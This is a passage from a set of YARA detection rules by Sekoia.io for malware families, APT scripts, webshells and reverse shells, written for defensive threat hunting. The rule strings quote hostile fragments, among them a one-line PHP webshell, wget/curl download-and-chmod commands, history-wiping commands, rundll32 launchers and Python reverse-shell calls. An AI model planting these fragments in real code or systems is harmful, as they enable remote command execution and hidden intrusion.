		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/downloader_win_curl_agent.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "b34375ec051c969adec82901c1130b0a389261912559d70c652ee826cb2d4107"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "%s\\marcoor.dll" wide
		$ = "curl -A cur1-agent -L %s -s -d dl"
		$ = "curl -A cur1-agent -L %s -s -d da"
		$ = "cmd /c timeout /t 10 & rundll32 \"%s\" #1" wide
		$ = "cmd /c timeout /t 10 & Del /f /q \"%s\" & attrib -s -h \"%s\" & rundll32 \"%s\" #1" wide

	condition:
		3 of them
}

rule SEKOIA_Apt_Apt41_Powershell_Collection_Script : FILE
{
	meta:
		description = "Detects PowerShell collection script"
		author = "Sekoia.io"
		id = "55b6cc3e-24b2-4faa-a7fb-b4203a8e6d83"
		date = "2023-11-15"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_apt41_powershell_collection_script.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "8b0462636c9f6270baff2bf09638e94db6d5a0472b8216ddd1919a77b6a63aca"
		score = 75
		quality = 70
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "$yestoday.ToString(" ascii wide nocase
		$ = "$m.LastAccessTime -" ascii wide nocase
		$ = "$fmat=" ascii wide nocase
		$ = "$computername" ascii wide nocase
		$ = "Rar.exe" ascii wide nocase

	condition:
		filesize < 10KB and all of them
}

rule SEKOIA_Webshell_Icesword_Strings : FILE
{
	meta:
		description = "Detects icesword webshell"
		author = "Sekoia.io"
		id = "2c6b3cec-4200-4386-8cd5-4004c9b5b96a"
		date = "2024-11-22"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/webshell_icesword_strings.yar#L1-L20"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "0447352827e61696304a8e3d34e1d270"
		hash = "f49cfcda0abdefa385eda7ec7e7a5411"
		hash = "e1518388375ba772ed20503ec6dc6c8a"
		hash = "ecf08cd6af127e01f913354529174a23"
		logic_hash = "25ea8c1f4756595e63f09dfdfd1cb0e9bbf1d05e46150e22993de95d9f758385"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "&fsAction=rename&newName="
		$ = "&fsAction=copyto&dstPath="

	condition:
		2 of them and filesize < 100KB
}

rule SEKOIA_Tool_Enum4Linux_Strings
{
	meta:
		description = "Detects enum4linux based on strings"
		author = "Sekoia.io"
		id = "6b3094fe-1292-4da3-a1ed-9e255be531da"
		date = "2024-02-02"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/tool_enum4linux_strings.yar#L1-L22"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "d3f7ddbdfb679b34777298aec84464d55fac7600b855526a7f13d8c8f17ab888"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "my $os_info = `$command`;"
		$ = "($global_workgroup) = $os_info =~"
		$ = "sub enum_groups {"
		$ = "if ($shares =~ /NT_STATUS_ACCESS_DENIED/) {"
		$ = "Can't open share list file $shares_file"
		$ = "my $users = `$command`;"
		$ = "my @shares = <SHARES>;"
		$ = "foreach my $grouptype (\"builtin\", \"domain\") {"

	condition:
		6 of them
}

rule SEKOIA_Loader_Win_Piccassoloader : CVE_2023_38831
{
	meta:
		description = "Detect the variant of Picasso used by GhostWriter as CVE-2023-38831 exploitation payload"
		author = "Sekoia.io"
		id = "91d9c2de-451e-467e-8f5c-38bbcce92b72"
		date = "2023-09-07"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/loader_win_piccassoloader.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "93e598f6c70dcb1ddf20ea926af72241e135bdf910f3721a7a0c3036f6a3d1b9"
		score = 75
		quality = 76
		tags = "CVE-2023-38831"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = {2c 27 44 65 63 72 79 70 74 6f 72 27 2c 27 6e 6f 64 65 27 2c 27 55 73 65 72 2d}
		$ = {5c 78 32 30 43 68 72 6f 6d 65 2f 31 30 27 2c 27 67 67 65 72 27 2c 27 73 65 64 43 69 70 68 65 72 27 2c 27 5f 61 70 70 65 6e 64 27 2c 27 5f 45 4e 43 5f 58 46 4f 52 4d 27 2c 27 57 53 63 72 69 70 74 2e 53 68 27}

	condition:
		1 of them
}

rule SEKOIA_Apt_Kimsuky_Powershell : FILE
{
	meta:
		description = "Powershell scripts used by Kimsuky. If size < 3KB ok. If between 3 and 15, a check is needed"
		author = "Sekoia.io"
		id = "b7f812e0-d08b-40fe-908a-dc5765d6bc66"
		date = "2024-09-23"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_kimsuky_powershell.yar#L1-L21"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "6babb53d881448dc58dd7c32fcd4208a"
		hash = "29ec7a4495ea512d44d33c9847893200"
		hash = "fde68771cebd7ecd81721b0dff5b7869"
		hash = "0c3fd7f45688d5ddb9f0107877ce2fbd"
		hash = "1a1723be720c1d9cd57cf4a6a112df79"
		logic_hash = "7436d8cba8a8caaf95786c38c4ceee4426dc7e36ae3eeed5d3162310cd76091d"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = ".ToCharArray();[array]::Reverse(" ascii
		$ = ");$res = -join ($bytes -as [char[]]);Invoke-Expression $res;" ascii

	condition:
		all of them and filesize < 15KB
}

rule SEKOIA_Backdoor_Powershellempire_Python : FILE
{
	meta:
		description = "Detects Empire Python version"
		author = "Sekoia.io"
		id = "c2913f60-46a2-42c1-8569-72568eaddaed"
		date = "2022-04-15"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/backdoor_powershellempire_python.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "81c74a73ff7fe02420f29a53b350f1b53964f5a04f0694fed5b1b4bd6cc5ad03"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "import sys,base64;exec"
		$ = "aW1wb3J0IHN5cztpbXBvcnQgcmUsIHN1YnByb2"

	condition:
		all of them and filesize < 1MB
}

rule SEKOIA_Apt_Konni_Check_Bat : FILE
{
	meta:
		description = "Script used to performs check before executing Konni"
		author = "Sekoia.io"
		id = "f05e6ba2-c128-4c17-8f74-f7640103c859"
		date = "2023-11-27"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_konni_check_bat.yar#L1-L23"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "13a9dd6978985eb17960794c6de2ee2e6411e6afeb705ff95ced72bc0efb5d8c"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = ":64BIT"
		$ = ":32BIT"
		$ = ":INSTALL"
		$ = ":EXIT"
		$ = "netpp.dll"
		$ = "wpns.dll"
		$ = "netpp64.dll"
		$ = "wpns64.dll"
		$ = "rundll32"

	condition:
		filesize < 1MB and 7 of them
}

rule SEKOIA_Apt_Badmagic_Installpzz_Pshscript : FILE
{
	meta:
		description = "Detects BadMagic InstallPZZ powershell script"
		author = "Sekoia.io"
		id = "d01bc217-9e14-498b-a92a-17f6aedec269"
		date = "2023-05-15"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_badmagic_installpzz_pshscript.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "58256cffd1d5060769f304393c22b6488abe9515eb7df2a967ba2fed85a9ec9a"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "start-job -ScriptBlock $script;"
		$ = "Start-Sleep -Second 1;"
		$ = "Write-Output \"$url$j"
		$ = "Start-Sleep -Second 2;"

	condition:
		all of them and filesize < 1KB
}

rule SEKOIA_Shell_Win_Danfuan : FILE
{
	meta:
		description = "Detect the Danfuan malware"
		author = "Sekoia.io"
		id = "d1cf9988-270b-4a22-bdd5-f40b625715a8"
		date = "2022-11-04"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/shell_win_danfuan.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "96929ef478a8773022233a4092b3c157867aae6ee185568a6327d033c05a68f1"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "<%@ WebHandler Language=\"C#\" class=\"DynamicCodeCompiler\"%>"
		$ = "CompilerResults compilerResults = compiler.CompileAssemblyFromSource(comPara, SourceText(txt))"
		$ = "MethodInfo objMifo = objInstance.GetType().GetMethod("

	condition:
		filesize < 15KB and all of them
}

rule SEKOIA_Generic_Python_Reverse_Shell : FILE
{
	meta:
		description = "Detects simple reverse shell written in Python"
		author = "Sekoia.io"
		id = "ab25f8db-e39d-4aa4-b431-cf5cd2e038e5"
		date = "2023-12-08"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_python_reverse_shell.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "ced9923ef8018796545d93d9ac8ba3138dd7d4e79db742eb3babcd94c8d3c304"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "import pty"
		$ = "lhost ="
		$ = "os.dup2(s.fileno(),0)"
		$ = "os.putenv(\"HISTFILE\",'/dev/null')"

	condition:
		filesize < 1KB and all of them
}

rule SEKOIA_Bot_Lin_Zerobot_Dec22 : FILE
{
	meta:
		description = "Detect the linux Zerobot implant using specific strings"
		author = "Sekoia.io"
		id = "ce028297-a526-4a6a-95db-8762fb5895f6"
		date = "2022-08-05"
		modified = "2024-12-19"
		reference = "https://www.fortinet.com/blog/threat-research/zerobot-new-go-based-botnet-campaign-targets-multiple-vulnerabilities"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/bot_lin_zerobot_dec22.yar#L1-L30"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "0f4faba9873fa360615b20bc637ecb40f56e6c7f65153f61a762e378320f94c1"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$str01 = "rm -rf "
		$str02 = "wget http://"
		$str03 = "curl -O http://"
		$str04 = "tftp"
		$str05 = "-c get"
		$str06 = "ftpget -v -u anonymous -P"
		$str07 = "chmod 777"
		$str08 = "nohup"
		$str09 = "/dev/null 2>&1 &"
		$str10 = "zero."
		$str11 = "ppc64le"
		$str12 = "riscv64"
		$str13 = "s390x"
		$str14 = "rm -rf ~/.bash_history"
		$str15 = "history -c"

	condition:
		11 of ( $str* ) and filesize < 10KB
}

rule SEKOIA_Backdoor_Oyster
{
	meta:
		description = "Detects files related to the Oyster backdoor."
		author = "Sekoia.io"
		id = "f95f98ea-1e52-45ae-8abf-a986f95d4ab2"
		date = "2024-08-29"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/backdoor_oyster.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "ffd84d0c7064bcd69121aa606bc642ff2b5c9927ba622260a02a9689c7ab8878"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "CleanUp30.dll" ascii fullword
		$s2 = "MSTeamsSetup_c_l_.exe" ascii fullword

	condition:
		all of them
}

rule SEKOIA_Apt_Gamaredon_Ddrdoh_Vbs_Downloader_Vbs : FILE
{
	meta:
		description = "Detects malicious VBScript executed by LNK/mshta"
		author = "Sekoia.io"
		id = "cc29d5d9-58bd-4f68-8673-daa41abfc7be"
		date = "2023-01-24"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_gamaredon_ddrdoh_vbs_downloader_vbs.yar#L1-L20"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "c91e1ce26c0735e8c68fe39f2fbeda8aed51cd4f9a0b967b5d184843728dcef4"
		score = 75
		quality = 78
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "b24gZXJyb3IgcmVzd" ascii
		$ = "BinaryStream.readtext" ascii nocase
		$ = "createobject(\"msxml2.domdocument.3.0\").createelement(" ascii nocase
		$ = "Dim cSecond, cMinute, CHour, cDay, cMonth, cYear" ascii nocase
		$ = "tDate & \"T\" & tTime"
		$ = "AutoOpen" ascii nocase

	condition:
		5 of them and filesize < 50KB
}

rule SEKOIA_Generic_Sharpshooter_Payload_8 : FILE
{
	meta:
		description = "Detects payload created by SharpShooter"
		author = "Sekoia.io"
		id = "e28a1cd3-f7b6-4a55-8229-484e0bbeb7cb"
		date = "2023-02-03"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_sharpshooter_payload_8.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "71e4eb41968818e1dd484a259af9eec30a517423b00da75ce21773bf695cbc7d"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "Private Function decodeHex(hex)"
		$ = "Dim serialized_obj"
		$ = "decodeHex = EL.NodeTypedValue"
		$ = "d.DynamicInvoke(al.ToArray()).CreateInstance(entry_class)"

	condition:
		all of them and filesize < 2MB
}

rule SEKOIA_Generic_Tor_Hidden_Service_Leading_To_Winports : FILE
{
	meta:
		description = "Detects malicious TOR redirection affecting RDP, NetBios"
		author = "Sekoia.io"
		id = "1e5c469b-f721-44af-87b3-1adf423719c1"
		date = "2023-09-07"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_tor_hidden_service_leading_to_winports.yar#L1-L21"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "39db199ba7fede8df4bdb505b071240dda96b74f66f818f90047dad338dc4a72"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "HiddenServiceDir "
		$s2 = "SocksPort "
		$s3 = "HiddenServicePort "
		$s4 = ":3389"
		$s5 = ":445"

	condition:
		$s1 and $s2 and ( $s4 in ( @s3 .. @s3 + 100 ) or $s5 in ( @s3 .. @s3 + 100 ) ) and filesize < 2000
}

rule SEKOIA_Apt_Scanbox_Obfuscated_Versions : FILE
{
	meta:
		description = "Detects obfuscated versions of the scanbox framework"
		author = "Sekoia.io"
		id = "2866cead-7f16-4895-80ef-aad6fb66e864"
		date = "2022-09-01"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_scanbox_obfuscated_versions.yar#L1-L20"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "0395d1ac9a593aa8249f6d16c485e431349cecf2f379d2b5bac466541f71968c"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "$_$_$_$__$_____$__$_$_$_$__$"
		$ = "NztCm_NcDkh"
		$ = "____$_$__$__$_______w____$_$__$__$_____i____$_$__$__$_____"
		$ = "391,379,398,381,386"
		$ = "plguinurl"
		$ = "plugin_timeout*1000"

	condition:
		2 of them and filesize < 500KB
}

rule SEKOIA_Malware_Win_Lyceum_Maldoc_Macro_20220613
{
	meta:
		description = "Detect the macro contained in Lyceum maldoc to deploy its malware"
		author = "Sekoia.io"
		id = "3046bffd-261f-4d5b-9015-f2e5fc31c9c9"
		date = "2022-06-13"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/malware_win_lyceum_maldoc_macro_20220613.yar#L1-L15"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "a9f4957e8198b4cb2229913a405b3e0fc97cbd3598bb583dbfdaf56ca278d4cb"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "ActiveDocument.InlineShapes(i).PictureFormat.Brightness = 0.5" ascii

	condition:
		all of them
}

rule SEKOIA_Apt_Sandworm_Orcshred_Apr2022 : FILE
{
	meta:
		description = "Detects the ORCSHRED script"
		author = "Sekoia.io"
		id = "1a88800c-29e1-4e2c-8374-f5a93dd9fd91"
		date = "2022-04-12"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_sandworm_orcshred_apr2022.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "de38cf43fa5cc756c26ae241f2e60636c2aabbe4254fdeca2340c62873498de7"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "find /etc -name os-release >"
		$ = "/bin/bash /var/"
		$ = "crontab -l >"
		$ = ".sh & disown"

	condition:
		3 of them and filesize < 2KB
}

rule SEKOIA_Ransomware_Win_Raworld
{
	meta:
		description = "Detects files related to stage 1 of a campaign from the ransomware group RA World."
		author = "Sekoia.io"
		id = "a9ed9c5a-7a0e-4c2e-90f4-d52f5589b2b8"
		date = "2024-07-24"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/ransomware_win_raworld.yar#L1-L23"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "583dd2ea8e20a87d0b67783d1dd59212eb133de1f945d5b4afad89e8a5017d35"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "Loder.exe" ascii fullword
		$s2 = "Stage2.exe" wide
		$s3 = "SYSVOL" wide
		$s4 = "Finish.exe" wide
		$s5 = "Exclude.exe" wide
		$s6 = "Stage3.exe" wide
		$s7 = "Pay.txt" ascii fullword
		$s8 = "RA World" ascii fullword
		$s9 = "Stage1.exe" ascii fullword

	condition:
		4 of them
}

rule SEKOIA_Guloader_Vbscript : FILE
{
	meta:
		description = "visual basic script delivering GuLoader"
		author = "Sekoia.io"
		id = "3472e403-b1e6-4fdf-9770-af42d505b556"
		date = "2024-02-07"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/guloader_vbscript.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "d0398b19ec57cff8afd52b06dc9da18788b1eefdf6be70650138e9b342d91d24"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = " = CreateObject(\"WScript.Shell\")"
		$s2 = " = Join("
		$s3 = ",vbnullstring)"

	condition:
		filesize < 20KB and all of them and #s1 > 1 and @s3- @s2 < 16
}

rule SEKOIA_Generic_Php_Webshell : FILE
{
	meta:
		description = "Detects generic webshell"
		author = "Sekoia.io"
		id = "415a96bd-11a4-40e7-8335-ac1f1a99d17c"
		date = "2023-12-08"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_php_webshell.yar#L1-L15"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "617264a785b8e9e87a39e12d7b72963d94e0686a174716347369fe71ab7a78af"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "system($_POST['a']);"

	condition:
		all of them and filesize < 500
}

rule SEKOIA_Generic_Sharpshooter_Payload_6 : FILE
{
	meta:
		description = "Detects payload created by SharpShooter"
		author = "Sekoia.io"
		id = "53506a3e-b0d8-4a1e-88d9-485e829f25cb"
		date = "2023-02-03"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_sharpshooter_payload_6.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "38919408d2d0a9f51822302f4f821bf5776f119bf0d1b54b71b1040c7ad59da5"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "function ${rc4Function}(r,o){for("
		$ = "function ${b64AndRC4Function}(r,o){var"
		$ = "Real-Time Scanning: No threats detected"
		$ = "Please wait while your file is being downloaded..."

	condition:
		3 of them and filesize < 2MB
}

rule SEKOIA_Apt_Apt28_Powershell_Ntlm_Stealer : FILE
{
	meta:
		description = "Detects the NTLM Stealer used by APT28 against UA energy sector"
		author = "Sekoia.io"
		id = "3fb5c472-6b1c-490e-b38f-4d4f1c472f43"
		date = "2023-09-07"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_apt28_powershell_ntlm_stealer.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "29d039bf7d7018ebbae187ae0f057161c3f9256076324f06167872adc0accfa7"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "'NTLM ' = [Convert]::ToBase64String"
		$ = ".Prefixes.Add('http://localhost:8080/')"
		$ = ".AddHeader('WWW-Authenticate', 'NTLM')"
		$ = "GetValues('Authorization');"
		$ = "[0] -split '\\s+';"

	condition:
		3 of them and filesize < 4000
}

rule SEKOIA_Generic_Sharpshooter_Payload_5 : FILE
{
	meta:
		description = "Detects payload created by SharpShooter"
		author = "Sekoia.io"
		id = "cb4d266e-f2b7-4642-a223-57180e66a9a6"
		date = "2023-02-03"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_sharpshooter_payload_5.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "a68342b5bb2622deb71432da85cc249f35ca5b7b5dc70e069d6dcb6e9488e97e"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "rc4 = function(key, str)"
		$ = "<job id=\"JS Code\""
		$ = "var e={},i,b=0,c,x,l=0,a,r="
		$ = "var plain = rc4("
		$ = "eval(plain);"

	condition:
		all of them and filesize < 2MB
}

rule SEKOIA_Apt_Unk_Hrserv_Memory_Commands_Strings
{
	meta:
		description = "Detects HrServ web shell memory commands"
		author = "Sekoia.io"
		id = "1b5f442a-e758-4bd5-a612-8b504a542d29"
		date = "2023-11-23"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_unk_hrserv_memory_commands_strings.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "a87c35658ded301c098f9ee8ee5886a54e89537eabd145cf82b0286c703a77d2"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "list all the process" ascii wide
		$ = "equal with cmd /c tasklist" ascii wide
		$ = "start target service by name" ascii wide
		$ = "query local process information by wmi." ascii wide
		$ = "upload local shellcode to" ascii wide

	condition:
		all of them
}

rule SEKOIA_Apt_Lazarus_Backdoored_Jslib : FILE
{
	meta:
		description = "Detects InvisibleFerret based on common ressource."
		author = "Sekoia.io"
		id = "73ffd449-93c8-494e-9c14-2e933b21a200"
		date = "2024-10-28"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_lazarus_backdoored_jslib.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "52e92be527690f4e63608cbc699e2f70"
		logic_hash = "205ad321afcb22ae2bf6cf2a58ce970ea9b0edda7fab60ddeda5ea36ecfe3cb9"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$obf = "(function(_0x" ascii
		$exp = "module.exports =" ascii

	condition:
		$exp in ( filesize -500 .. filesize ) and #obf == 1
}

rule SEKOIA_Apt_Stripedfly : FILE
{
	meta:
		description = "Detects string relative to Stripedfly malware"
		author = "Sekoia.io"
		id = "81968d34-3247-4965-ba44-55747370c90e"
		date = "2023-11-30"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_stripedfly.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "ded64ae30cf994162d4af649a34eadd4b8619cbced4392a6684129f8cf906136"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "{\"id\":%d,\"jsonrpc\":\"2.0\",\"method\":\"%s\",\"params\":%s}"
